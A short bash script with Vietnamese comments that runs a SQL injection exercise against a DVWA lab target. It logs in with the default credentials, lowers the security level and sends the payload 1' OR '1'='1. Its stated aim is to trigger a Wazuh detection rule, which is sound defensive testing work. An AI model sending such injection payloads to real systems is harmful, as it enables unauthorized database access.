#!/bin/bash
# Kịch bản 2 — SQL injection vào DVWA (chạy trên Kali Linux).
# Cổng 8080 trên WAN của pfSense được NAT về web server Debian DVWA trong DMZ (192.168.20.10).
# Kết quả mong đợi trên Wazuh: rule 100711 (level 12) từ /var/log/apache2/access.log.
# Chỉ chạy trong lab cô lập.

BASE="http://192.168.31.140:8080/DVWA"

# 1) Lấy user_token (CSRF token) ở trang đăng nhập
curl -s -c cookies.txt "$BASE/login.php" -o login.html
TOKEN=$(grep user_token login.html | sed -E 's/.*value='\''([^'\'']+)'\''.*/\1/')
echo "$TOKEN"

# 2) Đăng nhập DVWA bằng tài khoản mặc định
curl -s -b cookies.txt -c cookies.txt \
  -d "username=admin&password=password&Login=Login&user_token=$TOKEN" \
  "$BASE/login.php" -o /dev/null

# 3) Đặt security level = low
curl -s -b cookies.txt "$BASE/security.php" -o security.html
TOKEN2=$(grep user_token security.html | sed -E 's/.*value='\''([^'\'']+)'\''.*/\1/')
echo "$TOKEN2"
curl -s -b cookies.txt -c cookies.txt \
  -d "security=low&seclev_submit=Submit&user_token=$TOKEN2" \
  "$BASE/security.php" -o /dev/null

# 4) Gửi payload SQLi tới endpoint vulnerabilities/sqli/
curl -s -b cookies.txt \
  "$BASE/vulnerabilities/sqli/?id=1'%20OR%20'1'%3D'1&Submit=Submit"
